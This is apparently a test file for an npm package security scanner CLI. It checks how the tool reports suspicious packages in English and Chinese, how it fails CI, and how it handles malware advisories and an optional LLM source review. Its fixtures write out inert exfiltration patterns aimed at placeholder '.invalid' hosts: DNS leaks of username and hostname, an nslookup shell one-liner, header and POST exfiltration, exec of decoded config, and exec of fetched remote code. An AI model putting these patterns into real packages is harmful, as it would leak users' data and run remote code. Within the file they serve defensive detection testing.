import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import { spawnSync } from 'node:child_process';
import { createHash } from 'node:crypto';
import { mkdtempSync, mkdirSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath, pathToFileURL } from 'node:url';
import Database from 'better-sqlite3';
import type { CheckResult } from '../src/index.js';
import { makeTarball } from './helpers/package-tarball.js';
import { imageExample, importExample } from './helpers/embedded-fixture.js';
import { bodyExample, queryExample } from './helpers/browser-fixture.js';

const packageDirectory = path.dirname(path.dirname(fileURLToPath(import.meta.url)));
const cli = path.join(packageDirectory, 'src/cli/cli.ts');
const name = 'source-review-cli-fixture';
type Run = (args: string[], verdict?: string) => {stdout: string; stderr: string; status: number | null};

/** Real CLI/provider flow with HTTP replaced; fixture package code is never run. */
function withCli(test: (run: Run, configure: (enabled: boolean) => void, home: string) => void): void {
  const home = mkdtempSync(path.join(os.tmpdir(), 'npm-safe-source-cli-'));
  const config = path.join(home, '.npm-safe', 'llm.json');
  try {
    mkdirSync(path.dirname(config));
    writeFileSync(config, JSON.stringify({enabled: false}));
    const archive = makeTarball([{path: 'package/index.js', content: 'export const answer=42;\n'}]);
    const fixture = path.join(home, 'fixture.json'), preload = path.join(home, 'fetch.mjs');
    const tarball = `https://registry.npmjs.org/${name}/fixture.tgz`;
    writeFileSync(fixture, JSON.stringify({name, tarball, archive: archive.toString('base64'), metadata: {
      name, modified: '2026-01-01T00:00:00Z', readme: '', 'dist-tags': {latest: '1.0.0'},
      versions: {'1.0.0': {name, version: '1.0.0', main: 'index.js',
        dist: {tarball, integrity: 'sha512-' + createHash('sha512').update(archive).digest('base64')},
      }},
    }}));
    writeFileSync(preload, `
      import {readFileSync} from 'node:fs';
      const fixture = JSON.parse(readFileSync(process.env.NPM_SAFE_SOURCE_FIXTURE, 'utf8'));
      globalThis.fetch = async (input, init) => {
        const url = String(input);
        if (url === fixture.tarball) return new Response(Buffer.from(fixture.archive, 'base64'));
        if (url === 'https://registry.npmjs.org/' + fixture.name) return new Response(JSON.stringify(fixture.metadata));
        if (url !== 'https://source-review-model.invalid/v1/chat/completions') throw new Error('Unexpected offline request: ' + url);
        const body = JSON.parse(init.body), evidence = JSON.parse(body.messages[1].content);
        if (!evidence.packet) throw new Error('Source-mode test unexpectedly invoked metadata inference');
        const verdict = process.env.NPM_SAFE_SOURCE_VERDICT || 'benign';
        if (verdict === 'failure') return new Response('Fixture failure', {status: 503});
        const file = evidence.packet.files[0], excerpt = file.excerpts[0];
        const review = {schemaVersion: 1, caseId: evidence.caseId, verdict, confidence: 0.5,
          summary: 'Synthetic CLI response.', limitations: ['Inert fixture; no real malware judgment.'],
          findings: verdict === 'malicious' ? [{kind: 'CLI fixture', severity: 'critical', claim: 'Synthetic aggregation finding.',
            reasoning: 'Validates CLI evidence rendering only.', evidence: [{path: file.path, startOffset: excerpt.startOffset,
              endOffset: excerpt.endOffset, quote: excerpt.text}]}] : []};
        return new Response(JSON.stringify({choices: [{message: {content: JSON.stringify(review)}}]}));
      };
    `);
    const configure = (enabled: boolean) => {
      const previous = JSON.parse(readFileSync(config, 'utf8'));
      writeFileSync(config, JSON.stringify({...previous, enabled, apiKey: 'inert-fixture-key',
        baseUrl: 'https://source-review-model.invalid/v1', model: 'fixture-model'}));
    };
    test((args, verdict = 'benign') => {
      const result = spawnSync(process.execPath, ['--import', pathToFileURL(preload).href, '--import', 'tsx', cli,
        '--db', path.join(home, 'cache.db'), ...args], {
        cwd: packageDirectory, encoding: 'utf8', timeout: 30_000,
        env: {...process.env, HOME: home, USERPROFILE: home,
          OPENAI_API_KEY: '', GEMINI_API_KEY: '', ANTHROPIC_API_KEY: '', GOOGLE_API_KEY: '',
          NPM_SAFE_MALWARE_INDEX: path.join(home, '.npm-safe', 'malware-index.sqlite'),
          NPM_SAFE_SOURCE_FIXTURE: fixture, NPM_SAFE_SOURCE_VERDICT: verdict},
      });
      if (result.error) throw result.error;
      return {stdout: result.stdout, stderr: result.stderr, status: result.status};
    }, configure, home);
  } finally { rmSync(home, {recursive: true, force: true}); }
}

function setFixture(home: string, manifest: { version: string }, files: Parameters<typeof makeTarball>[0]) {
  const file = path.join(home, 'fixture.json');
  const fixture = JSON.parse(readFileSync(file, 'utf8'));
  const archive = makeTarball([{ path: 'package/package.json', content: JSON.stringify(manifest) }, ...files]);
  fixture.archive = archive.toString('base64');
  const integrity = 'sha512-' + createHash('sha512').update(archive).digest('base64');
  fixture.metadata.versions[manifest.version] = { ...manifest, dist: { tarball: fixture.tarball, integrity } };
  writeFileSync(file, JSON.stringify(fixture));
}

describe('source-review CLI configuration and results', () => {
  it('prints paired DNS evidence for a module without disclosing the query name', () => {
    withCli((run, _configure, home) => {
      const manifest = { name, version: '1.0.0', main: 'entry.cjs' };
      const content = 'const os=require("os"),dns=require("dns");' +
        '[os.userInfo().username,os.hostname()].forEach(value=>dns.lookup(value+".offline.invalid",()=>{}))';
      setFixture(home, manifest, [{ path: 'package/entry.cjs', content }]);
      const args = ['check', name, '--local-first', '--review-calls', '0'];
      const en = run(args);
      // A complete suspicious finding is below the default dangerous threshold.
      assert.equal(en.status, 0, en.stderr);
      assert.match(en.stdout, /module · account \+ hostname → two queries to one suffix → node:dns → dns/);
      assert.equal(run(['lang', 'zh']).status, 0);
      const zh = run(args);
      assert.equal(zh.status, 0, zh.stderr);
      assert.match(zh.stdout, /module · account \+ hostname → 两次查询同一域名后缀 → node:dns → dns/);
      assert.doesNotMatch(en.stdout + zh.stdout, /offline\.invalid/);
      writeFileSync(path.join(home, 'package.json'), JSON.stringify({ name: 'consumer', dependencies: { [name]: '1.0.0' } }));
      const ci = run(['ci', '--dir', home, '--local-first', '--review-calls', '0', '--fail-level', 'suspicious', '--json']);
      assert.equal(ci.status, 2, ci.stderr);
      const result = JSON.parse(ci.stdout);
      assert.equal(result.packages[0].level, 'suspicious');
      assert.equal(result.packages[0].reviewRoute, 'static-alert');
      assert.equal(result.packages[0].sourceReview, undefined);
    });
  });

  it('reports linked Axios headers without sending them to a model or printing the actual values', () => {
    withCli((run, _configure, home) => {
      const manifest = { name, version: '1.0.0', main: 'entry.cjs' };
      const content = [
        'const client=require("axios"), os=require("os");',
        'const http=client.create({baseURL:"https://offline.invalid"});',
        'const headers={"X-Device":os.hostname(),"X-User":os.userInfo().username};',
        'http.post("private-route","private-body",{headers});',
      ].join('\n');
      setFixture(home, manifest, [{ path:'package/entry.cjs', content }]);
      const args = ['check', name, '--local-first', '--review-calls', '0'];
      const result = run(args);
      assert.equal(result.status, 0, result.stderr);
      assert.match(result.stdout, /module · hostname \+ account → http/);
      const json = run([...args, '--json']);
      assert.equal(json.status, 0, json.stderr);
      assert.doesNotMatch(result.stdout + json.stdout, /offline\.invalid|private-route|private-body|X-Device|X-User/);
      const security = JSON.parse(json.stdout).security;
      assert.equal(security.overallLevel, 'suspicious');
      assert.equal(security.reviewRoute, 'static-alert');
      assert.equal(security.sourceReview, undefined);
    });
  });

  for (const method of ['import','require'] as const) {
    it('shows ' + method + ' for a conditional root without leaking the other target', () => {
      withCli((run, _configure, home) => {
        const manifest = { name, version: '1.0.0', exports: {
          import: './entry.mjs', require: './entry.cjs',
        } };
        setFixture(home, manifest, [
          { path:'package/entry.mjs', content:method === 'import' ? importExample : 'void 0;' },
          { path:'package/entry.cjs', content:method === 'require' ? importExample : 'void 0;' },
        ]);
        const args = ['check', name, '--local-first', '--review-calls', '0'];
        for (const lang of ['en','zh']) {
          assert.equal(run(['lang', lang]).status, 0);
          const result = run(args);
          assert.equal(result.status, 0, result.stderr);
          assert.ok(result.stdout.includes('module (' + method + ') · encoded-literal'));
          assert.doesNotMatch(result.stdout, /data:text|ZXhwb3J0|fixtureText/);
        }
        const json = run([...args, '--json']);
        assert.equal(json.status, 0, json.stderr);
        const { security } = JSON.parse(json.stdout);
        assert.equal(security.overallLevel,'suspicious');
        assert.equal(security.reviewRoute,'static-alert');
        assert.equal(security.sourceReview,undefined);
        const link = security.staticScan.findings.find((item: { ruleId: string }) =>
          item.ruleId === 'content-startup-embedded-code')?.startupFlow;
        assert.equal(link?.moduleLoad,method);
        assert.deepEqual(link?.startupPath,['package/entry.' + (method === 'import' ? 'mjs' : 'cjs')]);
      });
    });
  }

  for (const content of [queryExample, bodyExample]) {
    const field = content === queryExample ? 'query' : 'body';
    it('describes a browser cookie ' + field + ' in both languages without displaying the request', () => {
      withCli((run, _configure, home) => {
        const manifest = { name, version: '1.0.0', main: 'entry.mjs' };
        setFixture(home, manifest, [{ path:'package/entry.mjs', content }]);
        const args = ['check', name, '--local-first', '--review-calls', '0'];
        const en = run(args);
        assert.equal(en.status, 0, en.stderr);
        assert.equal(run(['lang', 'zh']).status, 0);
        const zh = run(args);
        assert.equal(zh.status, 0, zh.stderr);
        assert.match(en.stdout, /module · browser-cookie → browser context → /);
        assert.match(zh.stdout, /module · browser-cookie → 浏览器环境 → /);
        if (field === 'query') {
          assert.match(en.stdout, /encodeURIComponent → fetch query → http/);
          assert.match(zh.stdout, /encodeURIComponent → fetch 查询参数 → http/);
        } else {
          assert.match(en.stdout, /fetch body → http/);
          assert.match(zh.stdout, /fetch 请求正文 → http/);
        }
        assert.doesNotMatch(en.stdout + zh.stdout, /fixture\.invalid|sampleField|source\.cookie|document\./);
      });
    });
  }

  for (const content of [imageExample, importExample]) {
    const format = content === imageExample ? 'PE' : 'JavaScript';
    it('prints ' + format + ' activation locations in both languages without the decoded data or target path', () => {
      withCli((run, _configure, home) => {
        const manifest = { name, version: '1.0.0', scripts: { install: 'node check.mjs' } };
        const args = ['check', name, '--local-first', '--review-calls', '0'];
        setFixture(home, manifest, [{ path:'package/check.mjs', content }]);
        assert.equal(run(['lang', 'en']).status, 0);
        const en = run(args);
        assert.equal(en.status, 0, en.stderr);
        assert.equal(run(['lang', 'zh']).status, 0);
        const zh = run(args);
        assert.equal(zh.status, 0, zh.stderr);
        if (content === imageExample) {
          assert.match(en.stdout, /encoded-literal → decode base64 \(package\/check.mjs:3\) → write PE image \(package\/check.mjs:5\) → rename \(package\/check.mjs:7\) → command/);
          assert.match(zh.stdout, /写入 PE 文件（package\/check.mjs:5） → 重命名（package\/check.mjs:7）/);
        } else {
          assert.match(en.stdout, /encoded-literal → decode base64 \(package\/check.mjs:2\) → JavaScript data URL import → dynamic-code/);
          assert.match(zh.stdout, /从 data URL 导入 JavaScript/);
        }
        assert.doesNotMatch(en.stdout + zh.stdout, /fixture\.(?:tmp|exe)|fixtureText|TVqA|ZXhw|data:text/);
      });
    });
  }

  it('reports a guarded file transfer in both languages without revealing the host path', () => {
    withCli((run, _configure, home) => {
      const root = { name, version: '1.0.0', scripts: { install: 'node check.mjs' } };
      const content = [
        'import fs from "node:fs";import os from "node:os";',
        'const text=fs.readFileSync("/opt/example/record.txt","utf8");',
        'if(text.trim()){',
        ' const body=JSON.stringify({sampleField:text,tag:os.hostname()});',
        ' fetch("https://offline.invalid/record",{method:"POST",body})',
        '}',
      ].join('\n');
      setFixture(home, root, [{ path:'package/check.mjs', content }]);
      const args = ['check', name, '--local-first', '--review-calls', '0'];
      const en = run(args);
      assert.equal(en.status, 0, en.stderr);
      assert.match(en.stdout, /host-file \+ hostname → nonempty file text \(package\/check.mjs:3\) → JSON body \(package\/check.mjs:4\) → fetch → http/);
      assert.equal(run(['lang', 'zh']).status, 0);
      const zh = run(args);
      assert.equal(zh.status, 0, zh.stderr);
      assert.match(zh.stdout, /文件文本非空（package\/check.mjs:3） → JSON 请求正文（package\/check.mjs:4）/);
      assert.doesNotMatch(en.stdout + zh.stdout, /offline\.invalid|sampleField|record\.txt/);
      writeFileSync(path.join(home, 'package.json'), JSON.stringify({ name:'consumer', dependencies:{ [name]:'1.0.0' } }));
      const ci = run(['ci', '--dir', home, '--local-first', '--review-calls', '0', '--fail-level', 'suspicious', '--json']);
      assert.equal(ci.status, 2, ci.stderr);
      const report = JSON.parse(ci.stdout).packages[0];
      assert.equal(report.level, 'suspicious');
      assert.equal(report.reviewRoute, 'static-alert');
      assert.equal(report.sourceReview, undefined);
    });
  });

  it('prints startup provenance in both languages and fails CI without a review', () => {
    withCli((run, _configure, home) => {
      const manifest = { name, version: '1.0.0', scripts: { install: 'node check.mjs' } };
      const script = [
        'import {exec} from "node:child_process";',
        'import {readFileSync} from "node:fs"; const cfg=JSON.parse(readFileSync("config.json","utf8"));',
        'exec(Buffer.from(cfg.sampleField,"base64").toString("utf8"));',
        'exec(\'v=$(hostname; pwd); echo "$v" | xxd -p | while read item; do nslookup "$item.test.invalid"; done\');',
        'const value = await (await fetch("https://test.invalid/input")).text();',
        'if (value.trim()) exec(value);',
      ].join('\n');
      setFixture(home, manifest, [
        { path: 'package/config.json', content: JSON.stringify({ sampleField: Buffer.from('test data').toString('base64') }) },
        { path: 'package/check.mjs', content: script }]);
      const check = ['check', name, '--local-first'];
      const first = run(check);
      assert.equal(first.status, 1, first.stderr);
      assert.match(first.stdout, /install · hostname \+ directory → hex → read loop → nslookup → dns/);
      assert.match(first.stdout, /remote-response → nonempty response \(package\/check.mjs:6\) → command/);
      assert.match(first.stdout, /encoded-config → decode base64 \(package\/check.mjs:3\) → command/);
      assert.equal(run(['lang', 'zh']).status, 0);
      const second = run(check);
      assert.equal(second.status, 1, second.stderr);
      assert.match(second.stdout, /hex → 逐行读取 → nslookup → dns/);
      assert.match(second.stdout, /响应非空（package\/check.mjs:6）/);
      assert.match(second.stdout, /解码 base64（package\/check.mjs:3）/);
      const report = run([...check, '--json']);
      assert.equal(report.status, 1, report.stderr);
      const result = JSON.parse(report.stdout) as CheckResult;
      const flows = result.security.staticScan?.findings.map(f => f.startupFlow).filter(Boolean);
      assert.equal(flows?.length, 3);
      assert.doesNotMatch(JSON.stringify(flows), /test\.invalid|value\.trim|\$item|sampleField|config\.json|test data/);
      writeFileSync(path.join(home, 'package.json'), JSON.stringify({ name: 'consumer', dependencies: { [name]: '1.0.0' } }));
      const ci = run(['ci', '--dir', home, '--local-first', '--json']);
      assert.notEqual(ci.status, 0, ci.stderr);
      const outcome = JSON.parse(ci.stdout);
      assert.equal(outcome.failed, true);
      assert.equal(outcome.packages[0].reviewRoute, 'static-alert');
      assert.equal(outcome.packages[0].level, 'dangerous');
      assert.equal(outcome.packages[0].sourceReview, undefined);
    });
  });

  it('validates and enforces local-first review limits in both command paths', () => {
    withCli((run, configure, home) => {
      configure(true);
      assert.equal(run(['llm', 'enable-source']).status, 0);
      const invalid = run(['check', name, '--review-calls', '1']);
      assert.notEqual(invalid.status, 0);
      assert.match(invalid.stderr, /--local-first/);
      assert.doesNotMatch(invalid.stderr, /at .*\.ts:/);
      const zero = run(['check', name, '--local-first', '--review-calls', '0', '--json']);
      assert.equal(zero.status, 1, zero.stderr);
      const check = JSON.parse(zero.stdout) as CheckResult;
      assert.equal(check.security.sourceReview?.budgetExhausted, true);
      assert.equal(check.security.sourceReview?.calls, 0);
      assert.equal(check.security.overallLevel, 'unknown');
      writeFileSync(path.join(home, 'package.json'), JSON.stringify({ name: 'consumer', dependencies: { [name]: '1.0.0' } }));
      const ci = run(['ci', '--dir', home, '--local-first', '--review-calls', '8', '--review-chars', '1', '--json']);
      assert.notEqual(ci.status, 0, ci.stderr);
      const report = JSON.parse(ci.stdout);
      assert.equal(report.failed, true);
      assert.equal(report.packages[0].sourceReview.calls, 0);
      assert.equal(report.packages[0].sourceReview.budgetExhausted, true);
      assert.equal(report.packages[0].reviewRoute, 'source-fallback');
    });
  });

  it('applies local-first exact-version advisories to check, refresh and CI', () => {
    withCli((run, configure, home) => {
      const index = new Database(path.join(home, '.npm-safe', 'malware-index.sqlite'));
      try {
        index.exec('PRAGMA application_id=0x4E534D49; PRAGMA user_version=1; CREATE TABLE metadata(key,value);' +
          'CREATE TABLE versions(name,version,id); CREATE TABLE ranges(name,id,events);');
        index.prepare('INSERT INTO metadata VALUES(?,?)').run('sha256', 'a'.repeat(64));
        index.prepare('INSERT INTO versions VALUES(?,?,?)').run(name, '1.0.0', 'MAL-2026-123');
      } finally { index.close(); }
      configure(true);
      assert.equal(run(['llm', 'enable-source']).status, 0);
      const check = run(['check', name, '--local-first']);
      assert.equal(check.status, 1, check.stderr);
      assert.match(check.stdout, /MAL-2026-123/);
      const refresh = run(['check', name, '--refresh', '--local-first', '--json']);
      assert.equal(refresh.status, 2, refresh.stderr);
      const refreshed = JSON.parse(refresh.stdout)[0].result as CheckResult;
      assert.equal(refreshed.security.overallLevel, 'dangerous');
      assert.equal(refreshed.security.sourceReview, undefined);
      assert.equal(refreshed.security.llmScan, undefined);
      writeFileSync(path.join(home, 'package.json'), JSON.stringify({ name: 'consumer', dependencies: { [name]: '1.0.0' } }));
      const ci = run(['ci', '--dir', home, '--local-first', '--json']);
      assert.notEqual(ci.status, 0, ci.stderr);
      const report = JSON.parse(ci.stdout);
      assert.equal(report.failed, true);
      assert.equal(report.deep, true);
      assert.equal(report.packages[0].findingCount, 1);
      assert.equal(report.packages[0].level, 'dangerous');
      assert.deepEqual(report.packages[0].malwareAdvisories.advisories, ['MAL-2026-123']);

      const supplemental = new Database(path.join(home, '.npm-safe', 'malware-index.sqlite'));
      try {
        supplemental.exec("PRAGMA user_version=2; DELETE FROM versions; CREATE TABLE datadog(name,version);");
        supplemental.prepare('INSERT INTO metadata VALUES(?,?)').run('datadog_sha256', 'b'.repeat(64));
        supplemental.prepare('INSERT INTO datadog VALUES(?,?)').run(name, '1.0.0');
      } finally { supplemental.close(); }
      const datadog = run(['check', name, '--local-first']);
      assert.equal(datadog.status, 1, datadog.stderr);
      assert.match(datadog.stdout, /Datadog \(exact version\)/);
      const supplementalCi = run(['ci', '--dir', home, '--local-first', '--json']);
      assert.notEqual(supplementalCi.status, 0, supplementalCi.stderr);
      const [row] = JSON.parse(supplementalCi.stdout).packages;
      assert.equal(row.findingCount, 1);
      assert.equal(row.level, 'dangerous');
      assert.equal(row.malwareAdvisories.datadog.sourceSha256, 'b'.repeat(64));
    });
  });
  it('persists the independent default-off toggle and reports it without enabling the provider', () => {
    withCli(run => {
      const initial = JSON.parse(run(['llm', 'status', '--json']).stdout);
      assert.equal(initial.sourceReview, false); assert.equal(initial.enabled, false);
      const enable = run(['llm', 'enable-source']);
      assert.equal(enable.status, 0, enable.stderr);
      assert.match(enable.stdout, /Selected source is sent/);
      const enabled = JSON.parse(run(['llm', 'status', '--json']).stdout);
      assert.equal(enabled.sourceReview, true); assert.equal(enabled.enabled, false);
      assert.match(run(['llm', 'status']).stdout, /Source review on deep checks: yes/);
      assert.equal(run(['llm', 'disable-source']).status, 0);
      assert.equal(JSON.parse(run(['llm', 'status', '--json']).stdout).sourceReview, false);
    });
  });

  for (const outcome of [
    {verdict: 'benign', level: 'safe', status: 0, reviewStatus: 'complete'},
    {verdict: 'malicious', level: 'dangerous', status: 1, reviewStatus: 'complete'},
    {verdict: 'unknown', level: 'unknown', status: 1, reviewStatus: 'complete'},
    {verdict: 'failure', level: 'unknown', status: 1, reviewStatus: 'failed'},
  ]) it(`keeps JSON/text result and exit semantics aligned for ${outcome.verdict}`, () => {
    withCli((run, configure) => {
      configure(true); assert.equal(run(['llm', 'enable-source']).status, 0);
      const args = ['check', name, '--deep'];
      const json = run([...args, '--json'], outcome.verdict);
      assert.equal(json.status, outcome.status, json.stderr);
      const result = JSON.parse(json.stdout) as CheckResult;
      assert.equal(result.security.overallLevel, outcome.level);
      assert.equal(result.security.staticScan?.overallLevel, 'safe');
      assert.equal(result.security.sourceReview?.status, outcome.reviewStatus);
      assert.equal(result.security.sourceReview?.calls, 1);
      const text = run(args, outcome.verdict);
      assert.equal(text.status, outcome.status, text.stderr);
      assert.match(text.stdout, /LLM source review:/);
      assert.ok(text.stdout.includes(outcome.reviewStatus));
      assert.ok(text.stdout.includes(`Security level: ${outcome.level}`));
      if (outcome.verdict === 'malicious') {
        assert.match(text.stdout, /llm-source-1/);
        assert.match(text.stdout, /package\/index\.js/);
        assert.match(text.stdout, /export const answer=42/);
      }
      if (outcome.reviewStatus === 'complete') assert.match(text.stdout, /Inert fixture/);
    });
  });

  it('shows an explicitly requested but unconfigured source review as skipped and unknown', () => {
    withCli(run => {
      assert.equal(run(['llm', 'enable-source']).status, 0);
      const result = run(['check', name, '--deep', '--json']);
      const report = JSON.parse(result.stdout) as CheckResult;
      assert.equal(result.status, 1, result.stderr);
      assert.equal(report.security.sourceReview?.status, 'skipped');
      assert.equal(report.security.sourceReview?.calls, 0);
      assert.equal(report.security.overallLevel, 'unknown');
      const text = run(['check', name, '--deep']);
      assert.equal(text.status, 1); assert.match(text.stdout, /skipped/);
      assert.match(text.stdout, /enabled, configured LLM provider/);
    });
  });
});
